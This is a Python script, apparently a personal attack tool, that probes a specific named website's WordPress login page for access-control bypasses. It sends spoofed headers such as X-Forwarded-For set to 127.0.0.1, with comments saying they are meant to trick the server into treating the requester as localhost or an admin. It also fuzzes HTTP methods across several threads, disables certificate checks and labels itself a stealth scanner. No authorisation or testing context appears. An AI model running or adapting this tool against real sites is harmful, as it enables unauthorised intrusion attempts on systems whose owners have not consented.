import requests
import random
import concurrent.futures
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://everphone.com/wp-login.php"
THREADS = 5  # Speed control (Ultrasonic but safe)

# Headers to trick server into thinking we are Localhost/Admin
BYPASS_HEADERS = [
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Remote-IP": "127.0.0.1"},
    {"X-Remote-Addr": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Host": "127.0.0.1"},
    {"X-Forwared-Host": "127.0.0.1"},
    {"Client-IP": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},
    {"Cluster-Client-IP": "127.0.0.1"}
]

# Different HTTP Methods to try
HTTP_METHODS = ["GET", "POST", "HEAD", "PUT", "TRACE", "OPTIONS"]

USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36"
]

def get_random_agent():
    return {"User-Agent": random.choice(USER_AGENTS)}

def analyze(response, desc, baseline_len):
    """
    Analyzes if the response is different from the baseline.
    """
    # 1. Check Status Code (Agar 403 se 200 hua to Bada Bug hai)
    if response.status_code == 200 and "login" not in response.text.lower():
         # Agar login page bypass ho gaya
         return True, f"POTENTIAL BYPASS! Status 200 but content changed."

    # 2. Check Size Difference (Anomaly)
    curr_len = len(response.content)
    diff = curr_len - baseline_len
    
    # Agar size me drastic change hai (e.g. +/- 500 bytes se zyada)
    if abs(diff) > 500:
        return True, f"Size Anomaly: {diff} bytes (Content Changed)"

    # 3. Check for Sensitive Info
    if "root:" in response.text or "admin" in response.text:
         return True, "Sensitive Data Leak detected"

    return False, ""

def scan_task(task_type, payload):
    """
    Executes a single scan task securely.
    """
    try:
        headers = get_random_agent()
        
        # Scenario A: Header Bypass
        if task_type == "header":
            headers.update(payload)
            resp = requests.get(TARGET, headers=headers, verify=False, timeout=5)
            desc = list(payload.keys())[0]

        # Scenario B: Method Fuzzing
        elif task_type == "method":
            method = payload
            resp = requests.request(method, TARGET, headers=headers, verify=False, timeout=5)
            desc = f"Method: {method}"

        return (resp, desc)
        
    except Exception as e:
        return (None, str(e))

def start_ultrasonic_scan():
    print(Fore.CYAN + Style.BRIGHT + f"""
    ===================================================
       ULTRASONIC STEALTH SCANNER (Multi-Threaded)
       Targeting: {TARGET}
    ===================================================
    """)
    
    # 1. Get Baseline
    print(Fore.YELLOW + "[*] Establishing Baseline...")
    try:
        base_resp = requests.get(TARGET, verify=False, timeout=10)
        base_len = len(base_resp.content)
        base_code = base_resp.status_code
        print(Fore.WHITE + f"    Baseline Status: {base_code} | Size: {base_len} bytes")
    except:
        print(Fore.RED + "[-] Target is down or blocking requests.")
        return

    print(Fore.YELLOW + "---------------------------------------------------")
    
    tasks = []
    
    # Prepare Tasks
    for header in BYPASS_HEADERS:
        tasks.append(("header", header))
    
    for method in HTTP_METHODS:
        tasks.append(("method", method))

    # Execute with ThreadPool (Ultrasonic Speed)
    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
        # Map tasks to function
        future_to_req = {executor.submit(scan_task, t[0], t[1]): t for t in tasks}
        
        for future in concurrent.futures.as_completed(future_to_req):
            resp, desc = future.result()
            
            if resp:
                is_interesting, msg = analyze(resp, desc, base_len)
                
                # Output Logic
                if is_interesting:
                    print(Fore.GREEN + Style.BRIGHT + f"[+] ALERT: {desc} -> {msg}")
                    print(Fore.GREEN + f"    Status: {resp.status_code} | Size: {len(resp.content)}")
                elif resp.status_code != base_code and resp.status_code != 405:
                    # 405 means Method Not Allowed (Common), ignore it.
                    # Anything else is interesting.
                    print(Fore.BLUE + f"[?] Interesting Status: {desc} -> Got {resp.status_code}")
                else:
                    # Stealth mode: Don't print failures to keep screen clean
                    pass 
            else:
                pass 

    print(Fore.CYAN + "\n[*] Ultrasonic Scan Completed.")

if __name__ == "__main__":
    start_ultrasonic_scan()
